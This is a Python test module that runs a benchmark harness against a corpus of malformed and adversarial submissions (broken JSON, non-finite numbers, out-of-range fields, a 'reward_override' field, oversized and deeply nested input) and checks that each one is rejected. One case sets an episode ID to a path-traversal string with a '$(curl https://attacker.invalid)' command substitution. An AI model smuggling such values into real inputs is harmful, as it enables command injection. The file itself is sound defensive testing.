"""Executable malformed-submission corpus for the ModelBench pilot gate."""

from __future__ import annotations

import copy
import enum
import json
import os
from dataclasses import dataclass
from pathlib import Path
from typing import Literal, Self

from pydantic import Field, model_validator

from simreplay.canonical import canonical_json_bytes, sha256_json
from simreplay.clinical_design import validate_clinical_action
from simreplay.clinical_design_schema import ClinicalDesignAction, ClinicalDesignBundle
from simreplay.modelbench_clinical import ModelBenchClinicalEpisode
from simreplay.modelbench_harness import HarnessKind, HarnessRunStatus, ScriptedHarnessAdapter
from simreplay.modelbench_ingress import MAX_MODELBENCH_ACTION_BYTES, ModelBenchIngressIssue
from simreplay.modelbench_runner import build_modelbench_system_spec, run_local_modelbench_episode
from simreplay.modelbench_schema import ModelBenchRunStatus, ModelBenchTier
from simreplay.modelbench_suite import GeneratedModelBenchSuite
from simreplay.schema import EngineDescriptor, EngineExecution, StrictModel

MALFORMED_CONFORMANCE_CORPUS_VERSION = 'simreplay.modelbench-malformed-conformance.v0.1'
MALFORMED_CONFORMANCE_GATE_REPORT_FILENAME = 'malformed-conformance-gate-report.json'


class MalformedSubmissionCategory(str, enum.Enum):
    MALFORMED_JSON = 'malformed_json'
    AMBIGUOUS_JSON = 'ambiguous_json'
    MISSING_FIELD = 'missing_field'
    EXTRA_FIELD = 'extra_field'
    WRONG_TYPE = 'wrong_type'
    NONFINITE_NUMBER = 'nonfinite_number'
    OUT_OF_RANGE = 'out_of_range'
    STALE_OR_FOREIGN_BINDING = 'stale_or_foreign_binding'
    OVERSIZED = 'oversized'
    PATHOLOGICAL_STRUCTURE = 'pathological_structure'
    INJECTION_STRING = 'injection_string'


class ExpectedRejectionLayer(str, enum.Enum):
    HARNESS_JSON = 'harness_json'
    CONTROLLER_ACTION = 'controller_action'


@dataclass(frozen=True)
class MalformedSubmissionCase:
    case_id: str
    category: MalformedSubmissionCategory
    raw_submission: str
    expected_rejection_layer: ExpectedRejectionLayer
    expected_ingress_issue: ModelBenchIngressIssue | None = None


class MalformedConformanceCaseResult(StrictModel):
    case_id: str = Field(pattern=r'^[a-z0-9][a-z0-9-]+$')
    category: MalformedSubmissionCategory
    expected_rejection_layer: ExpectedRejectionLayer
    repetition_count: int = Field(ge=2)
    receipt_statuses: tuple[ModelBenchRunStatus, ...] = Field(min_length=2)
    harness_statuses: tuple[HarnessRunStatus, ...] = Field(min_length=2)
    applied_rewards: tuple[float, ...] = Field(min_length=2)
    failure_reasons: tuple[str, ...] = Field(min_length=2)
    raw_submission_sha256: str
    simulator_dispatch_count: int = Field(ge=0)
    deterministic: bool
    passed: bool


class MalformedConformanceReport(StrictModel):
    schema_version: Literal['simreplay.modelbench-malformed-conformance.v0.1'] = MALFORMED_CONFORMANCE_CORPUS_VERSION
    suite_id: str
    suite_manifest_sha256: str
    episode_id: str
    corpus_case_count: int = Field(gt=0)
    repetitions_per_case: int = Field(ge=2)
    covered_categories: tuple[MalformedSubmissionCategory, ...] = Field(min_length=1)
    simulator_dispatch_count: int = Field(ge=0)
    cases: tuple[MalformedConformanceCaseResult, ...] = Field(min_length=1)
    status: Literal['pass', 'fail']


class MalformedConformanceGateReport(StrictModel):
    """All five conformance episodes under one frozen malformed-input gate."""

    schema_version: Literal['simreplay.modelbench-malformed-conformance-gate.v0.1'] = (
        'simreplay.modelbench-malformed-conformance-gate.v0.1'
    )
    operation: Literal['modelbench_malformed_conformance'] = 'modelbench_malformed_conformance'
    suite_id: str
    suite_manifest_sha256: str
    corpus_version: Literal['simreplay.modelbench-malformed-conformance.v0.1'] = MALFORMED_CONFORMANCE_CORPUS_VERSION
    episode_count: int = Field(gt=0)
    total_case_executions: int = Field(gt=0)
    simulator_dispatch_count: int = Field(ge=0)
    episode_reports: tuple[MalformedConformanceReport, ...] = Field(min_length=1)
    status: Literal['pass', 'fail']
    official_score_eligible: Literal[False] = False

    @model_validator(mode='after')
    def validate_gate_accounting(self) -> Self:
        if self.episode_count != 5 or len(self.episode_reports) != 5:
            raise ValueError('malformed-input gate requires exactly five conformance episode reports')
        episode_ids = tuple(report.episode_id for report in self.episode_reports)
        if len(set(episode_ids)) != 5:
            raise ValueError('malformed-input gate reports must cover five distinct episodes')
        if any(
            report.suite_id != self.suite_id or report.suite_manifest_sha256 != self.suite_manifest_sha256
            for report in self.episode_reports
        ):
            raise ValueError('malformed-input episode report is bound to a different suite')
        expected_executions = sum(
            report.corpus_case_count * report.repetitions_per_case for report in self.episode_reports
        )
        expected_dispatches = sum(report.simulator_dispatch_count for report in self.episode_reports)
        if self.total_case_executions != expected_executions:
            raise ValueError('malformed-input gate execution count does not match episode reports')
        if self.simulator_dispatch_count != expected_dispatches:
            raise ValueError('malformed-input gate dispatch count does not match episode reports')
        expected_status = (
            'pass'
            if expected_dispatches == 0 and all(report.status == 'pass' for report in self.episode_reports)
            else 'fail'
        )
        if self.status != expected_status:
            raise ValueError('malformed-input gate status does not match its episode reports')
        return self


class _SimulatorDispatchTrap:
    def __init__(self) -> None:
        self.call_count = 0

    def evaluate(self, **_kwargs: object) -> EngineExecution:
        self.call_count += 1
        raise RuntimeError('malformed-input conformance attempted simulator dispatch')

    def evaluate_shard(self, **_kwargs: object) -> None:
        self.call_count += 1
        raise RuntimeError('malformed-input conformance attempted sharded simulator dispatch')


def build_malformed_submission_corpus(
    bundle: ClinicalDesignBundle,
    reference_action: ClinicalDesignAction,
) -> tuple[MalformedSubmissionCase, ...]:
    """Bind a deterministic adversarial corpus to one valid episode action."""

    validate_clinical_action(bundle, reference_action)
    canonical = reference_action.model_dump(mode='json')
    compact = _dump(canonical)
    bounds = bundle.observation.design_bounds

    missing = copy.deepcopy(canonical)
    del missing['forecasts']

    extra = copy.deepcopy(canonical)
    extra['reward_override'] = 1.0

    wrong_type = copy.deepcopy(canonical)
    wrong_type['maximum_enrollment'] = str(reference_action.maximum_enrollment)

    null_numeric = copy.deepcopy(canonical)
    null_numeric['administrative_duration'] = None

    enrollment_out_of_range = copy.deepcopy(canonical)
    enrollment_out_of_range['maximum_enrollment'] = (
        bounds.maximum_enrollment.maximum + bounds.maximum_enrollment.multiple_of
    )

    boundary_out_of_range = copy.deepcopy(canonical)
    boundary_out_of_range['analyses'][0]['efficacy_z'] = bounds.efficacy_z.maximum + 1.0

    forecast_out_of_range = copy.deepcopy(canonical)
    forecast_out_of_range['forecasts']['expected_duration_under_target'] = (
        reference_action.administrative_duration + 1.0
    )

    stale = copy.deepcopy(canonical)
    stale['manifest_sha256'] = '0' * 64 if reference_action.manifest_sha256 != '0' * 64 else '1' * 64

    foreign = copy.deepcopy(canonical)
    foreign['episode_id'] = 'foreign-episode'

    too_many_looks = copy.deepcopy(canonical)
    too_many_looks['analyses'] = [copy.deepcopy(canonical['analyses'][0]) for _ in range(4)] + [
        copy.deepcopy(canonical['analyses'][-1])
    ]

    duplicate_look = copy.deepcopy(canonical)
    duplicate_look['analyses'] = [
        copy.deepcopy(canonical['analyses'][-1]),
        copy.deepcopy(canonical['analyses'][-1]),
    ]

    injected = copy.deepcopy(canonical)
    injected['episode_id'] = '../../oracle; $(curl https://attacker.invalid)'

    oversized_padding = MAX_MODELBENCH_ACTION_BYTES - len(compact.encode('utf-8')) + 1
    oversized_valid_json = compact + (' ' * oversized_padding)

    pathological_depth = 1_100
    deeply_nested = '{"unexpected":' + ('[' * pathological_depth) + '0' + (']' * pathological_depth) + '}'

    cases = (
        MalformedSubmissionCase(
            case_id='truncated-json',
            category=MalformedSubmissionCategory.MALFORMED_JSON,
            raw_submission='{"schema_version":',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='multiple-json-values',
            category=MalformedSubmissionCategory.MALFORMED_JSON,
            raw_submission=f'{compact}\n{{}}',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='top-level-array',
            category=MalformedSubmissionCategory.MALFORMED_JSON,
            raw_submission='[]',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='duplicate-key',
            category=MalformedSubmissionCategory.AMBIGUOUS_JSON,
            raw_submission='{"episode_id":"first","episode_id":"second"}',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='missing-forecasts',
            category=MalformedSubmissionCategory.MISSING_FIELD,
            raw_submission=_dump(missing),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
        MalformedSubmissionCase(
            case_id='extra-reward-override',
            category=MalformedSubmissionCategory.EXTRA_FIELD,
            raw_submission=_dump(extra),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
        MalformedSubmissionCase(
            case_id='numeric-string',
            category=MalformedSubmissionCategory.WRONG_TYPE,
            raw_submission=_dump(wrong_type),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
        MalformedSubmissionCase(
            case_id='null-duration',
            category=MalformedSubmissionCategory.WRONG_TYPE,
            raw_submission=_dump(null_numeric),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
        MalformedSubmissionCase(
            case_id='nan-token',
            category=MalformedSubmissionCategory.NONFINITE_NUMBER,
            raw_submission='{"administrative_duration":NaN}',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='infinity-token',
            category=MalformedSubmissionCategory.NONFINITE_NUMBER,
            raw_submission='{"administrative_duration":Infinity}',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='overflowing-exponent',
            category=MalformedSubmissionCategory.NONFINITE_NUMBER,
            raw_submission='{"administrative_duration":1e999}',
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='enrollment-above-bound',
            category=MalformedSubmissionCategory.OUT_OF_RANGE,
            raw_submission=_dump(enrollment_out_of_range),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_CONSTRAINT,
        ),
        MalformedSubmissionCase(
            case_id='efficacy-boundary-above-bound',
            category=MalformedSubmissionCategory.OUT_OF_RANGE,
            raw_submission=_dump(boundary_out_of_range),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_CONSTRAINT,
        ),
        MalformedSubmissionCase(
            case_id='forecast-exceeds-duration',
            category=MalformedSubmissionCategory.OUT_OF_RANGE,
            raw_submission=_dump(forecast_out_of_range),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_CONSTRAINT,
        ),
        MalformedSubmissionCase(
            case_id='stale-manifest-binding',
            category=MalformedSubmissionCategory.STALE_OR_FOREIGN_BINDING,
            raw_submission=_dump(stale),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_CONSTRAINT,
        ),
        MalformedSubmissionCase(
            case_id='foreign-episode-binding',
            category=MalformedSubmissionCategory.STALE_OR_FOREIGN_BINDING,
            raw_submission=_dump(foreign),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_CONSTRAINT,
        ),
        MalformedSubmissionCase(
            case_id='too-many-analysis-looks',
            category=MalformedSubmissionCategory.PATHOLOGICAL_STRUCTURE,
            raw_submission=_dump(too_many_looks),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
        MalformedSubmissionCase(
            case_id='duplicate-analysis-look',
            category=MalformedSubmissionCategory.PATHOLOGICAL_STRUCTURE,
            raw_submission=_dump(duplicate_look),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
        MalformedSubmissionCase(
            case_id='deeply-nested-object',
            category=MalformedSubmissionCategory.PATHOLOGICAL_STRUCTURE,
            raw_submission=deeply_nested,
            expected_rejection_layer=ExpectedRejectionLayer.HARNESS_JSON,
        ),
        MalformedSubmissionCase(
            case_id='oversized-valid-json',
            category=MalformedSubmissionCategory.OVERSIZED,
            raw_submission=oversized_valid_json,
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.ACTION_TOO_LARGE,
        ),
        MalformedSubmissionCase(
            case_id='injection-like-episode-id',
            category=MalformedSubmissionCategory.INJECTION_STRING,
            raw_submission=_dump(injected),
            expected_rejection_layer=ExpectedRejectionLayer.CONTROLLER_ACTION,
            expected_ingress_issue=ModelBenchIngressIssue.INVALID_ACTION_SCHEMA,
        ),
    )
    if len({case.case_id for case in cases}) != len(cases):
        raise RuntimeError('malformed-submission corpus contains duplicate case IDs')
    return cases


def run_malformed_submission_conformance(
    *,
    suite: GeneratedModelBenchSuite,
    episode: ModelBenchClinicalEpisode,
    workspace: Path,
    repetitions_per_case: int = 2,
) -> MalformedConformanceReport:
    """Exercise every malformed case through the parser-to-dispatch chain."""

    if suite.manifest.tier != ModelBenchTier.CONFORMANCE or episode.spec.tier != ModelBenchTier.CONFORMANCE:
        raise ValueError('malformed-submission conformance requires a conformance-tier episode')
    if repetitions_per_case < 2:
        raise ValueError('determinism checking requires at least two repetitions per case')
    suite.spec_for_episode(episode.spec.episode_id)

    system = build_modelbench_system_spec(
        system_id='malformed-ingress-conformance',
        harness=HarnessKind.SCRIPTED,
        harness_version=MALFORMED_CONFORMANCE_CORPUS_VERSION,
        executable='<scripted-harness>',
        requested_model='malformed-corpus-fixture',
        reasoning_effort=None,
        maximum_turns=1,
        wall_timeout_seconds=60,
        allowed_resolved_models=('malformed-corpus-fixture',),
    )
    cases = build_malformed_submission_corpus(episode.cohort.bundle, episode.cohort.reference_action)
    trap = _SimulatorDispatchTrap()
    case_results: list[MalformedConformanceCaseResult] = []

    for case in cases:
        dispatch_count_before = trap.call_count
        signatures: list[tuple[object, ...]] = []
        receipt_statuses: list[ModelBenchRunStatus] = []
        harness_statuses: list[HarnessRunStatus] = []
        applied_rewards: list[float] = []
        failure_reasons: list[str] = []
        raw_submission_hashes: list[str] = []
        semantic_passes: list[bool] = []

        for repetition in range(repetitions_per_case):
            harness = ScriptedHarnessAdapter(
                case.raw_submission,
                resolved_model='malformed-corpus-fixture',
            )
            result = run_local_modelbench_episode(
                suite=suite,
                episode=episode,
                system=system,
                harness=harness,
                evaluator_adapter=trap,
                workspace=(workspace / case.case_id / f'repetition-{repetition + 1}').resolve(),
                maximum_workers=1,
            )
            receipt = result.receipt
            failure_reason = receipt.failure_reason or ''
            expected_harness_status = (
                HarnessRunStatus.INVALID_OUTPUT
                if case.expected_rejection_layer == ExpectedRejectionLayer.HARNESS_JSON
                else HarnessRunStatus.SUCCESS
            )
            issue_matches = case.expected_ingress_issue is None or failure_reason == case.expected_ingress_issue.value
            semantic_passes.append(
                receipt.status == ModelBenchRunStatus.INVALID_SUBMISSION
                and result.harness_result.status == expected_harness_status
                and receipt.applied_reward == -1.0
                and receipt.raw_submission_sha256 is not None
                and receipt.validated_action_sha256 is None
                and result.action is None
                and result.score is None
                and issue_matches
            )
            signature = (
                receipt.status,
                result.harness_result.status,
                receipt.applied_reward,
                receipt.raw_submission_sha256,
                receipt.validated_action_sha256,
                failure_reason,
            )
            signatures.append(signature)
            receipt_statuses.append(receipt.status)
            harness_statuses.append(result.harness_result.status)
            applied_rewards.append(receipt.applied_reward)
            failure_reasons.append(failure_reason)
            raw_submission_hashes.append(receipt.raw_submission_sha256 or '')

        dispatch_count = trap.call_count - dispatch_count_before
        deterministic = len(set(signatures)) == 1
        case_results.append(
            MalformedConformanceCaseResult(
                case_id=case.case_id,
                category=case.category,
                expected_rejection_layer=case.expected_rejection_layer,
                repetition_count=repetitions_per_case,
                receipt_statuses=tuple(receipt_statuses),
                harness_statuses=tuple(harness_statuses),
                applied_rewards=tuple(applied_rewards),
                failure_reasons=tuple(failure_reasons),
                raw_submission_sha256=raw_submission_hashes[0],
                simulator_dispatch_count=dispatch_count,
                deterministic=deterministic,
                passed=all(semantic_passes) and deterministic and dispatch_count == 0,
            )
        )

    all_passed = all(result.passed for result in case_results) and trap.call_count == 0
    return MalformedConformanceReport(
        suite_id=suite.manifest.suite_id,
        suite_manifest_sha256=sha256_json(suite.manifest),
        episode_id=episode.spec.episode_id,
        corpus_case_count=len(cases),
        repetitions_per_case=repetitions_per_case,
        covered_categories=tuple(sorted({case.category for case in cases}, key=lambda item: item.value)),
        simulator_dispatch_count=trap.call_count,
        cases=tuple(case_results),
        status='pass' if all_passed else 'fail',
    )


def run_modelbench_malformed_conformance_gate(
    *,
    suite: GeneratedModelBenchSuite,
    engine_descriptor: EngineDescriptor,
    workspace: Path,
    repetitions_per_case: int = 2,
) -> MalformedConformanceGateReport:
    """Run the frozen malformed corpus through every conformance episode."""

    if suite.manifest.tier != ModelBenchTier.CONFORMANCE:
        raise ValueError('malformed-input gate requires the five-episode conformance suite')
    episode_reports = []
    for episode_id in (entry.episode_id for entry in suite.manifest.episodes):
        episode = suite.build_episode(
            episode_id,
            engine_descriptor=engine_descriptor,
        )
        episode_reports.append(
            run_malformed_submission_conformance(
                suite=suite,
                episode=episode,
                workspace=(workspace / episode_id).resolve(),
                repetitions_per_case=repetitions_per_case,
            )
        )
    total_dispatches = sum(report.simulator_dispatch_count for report in episode_reports)
    passed = (
        len(episode_reports) == 5
        and total_dispatches == 0
        and all(report.status == 'pass' for report in episode_reports)
    )
    return MalformedConformanceGateReport(
        suite_id=suite.manifest.suite_id,
        suite_manifest_sha256=sha256_json(suite.manifest),
        episode_count=len(episode_reports),
        total_case_executions=sum(report.corpus_case_count * report.repetitions_per_case for report in episode_reports),
        simulator_dispatch_count=total_dispatches,
        episode_reports=tuple(episode_reports),
        status='pass' if passed else 'fail',
    )


def write_malformed_conformance_gate_report(
    report: MalformedConformanceGateReport,
    output_directory: Path,
) -> Path:
    """Persist one immutable, owner-readable gate report."""

    root = output_directory.expanduser().absolute()
    if root.is_symlink():
        raise ValueError('malformed-conformance output directory cannot be a symlink')
    root.mkdir(mode=0o700, parents=True, exist_ok=True)
    os.chmod(root, 0o700)
    root_fd = os.open(
        root,
        os.O_RDONLY | getattr(os, 'O_DIRECTORY', 0) | getattr(os, 'O_NOFOLLOW', 0),
    )
    report_fd: int | None = None
    try:
        report_fd = os.open(
            MALFORMED_CONFORMANCE_GATE_REPORT_FILENAME,
            os.O_WRONLY | os.O_CREAT | os.O_EXCL | getattr(os, 'O_NOFOLLOW', 0),
            0o600,
            dir_fd=root_fd,
        )
        payload = canonical_json_bytes(report) + b'\n'
        offset = 0
        while offset < len(payload):
            written = os.write(report_fd, payload[offset:])
            if written <= 0:  # pragma: no cover - defensive filesystem failure
                raise OSError('malformed-conformance report write made no progress')
            offset += written
        os.fsync(report_fd)
        os.fchmod(report_fd, 0o400)
        os.fsync(root_fd)
    finally:
        if report_fd is not None:
            os.close(report_fd)
        os.close(root_fd)
    return root / MALFORMED_CONFORMANCE_GATE_REPORT_FILENAME


def _dump(payload: object) -> str:
    return json.dumps(payload, allow_nan=False, sort_keys=True, separators=(',', ':'))
